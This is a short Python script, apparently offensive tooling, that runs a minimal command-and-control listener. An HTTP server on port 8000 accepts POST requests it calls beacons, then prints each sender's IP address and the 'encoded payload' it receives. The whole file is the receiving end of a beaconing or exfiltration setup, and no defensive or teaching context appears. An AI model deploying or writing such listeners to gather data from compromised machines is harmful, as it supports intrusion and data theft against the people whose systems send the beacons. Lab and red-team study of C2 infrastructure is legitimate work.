from http.server import BaseHTTPRequestHandler, HTTPServer

class C2Handler(BaseHTTPRequestHandler):
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        print(f"\n[+] BEACON RECEIVED FROM {self.client_address[0]}")
        print(f"[+] Encoded Payload: {post_data.decode('utf-8')}")
        
        self.send_response(200)
        self.end_headers()

if __name__ == '__main__':
    server = HTTPServer(('0.0.0.0', 8000), C2Handler)
    print("Listening for beacons on port 8000...")
    server.serve_forever()
